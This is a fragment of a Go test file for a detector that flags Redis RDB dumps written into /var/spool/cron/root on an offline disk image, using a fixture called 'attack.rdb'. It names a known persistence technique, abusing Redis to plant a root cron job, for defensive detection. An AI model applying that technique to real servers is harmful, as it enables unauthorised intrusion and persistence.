		if _, ok := sniffRDB([]byte(s)); ok {
			t.Errorf("%q taken for a dump", s)
		}
	}
}

func TestOfflineDiskNeedsNoProc(t *testing.T) {
	fs := ordinary(t, "rocky9-redis.conf")
	fs.File("/var/spool/cron/root", data(t, "attack.rdb"), 0o600)
	ctx := fs.Context()
	if ctx.Proc != nil {
		t.Fatal("test wants no process view")
	}
	got := checktest.Run(t, Check{}, ctx)
	checktest.Want(t, got, check.Suspicious, "dump:/var/spool/cron/root")
	if Check.Meta(Check{}).NeedsProc {
		t.Error("the check must run without /proc")
	}
}
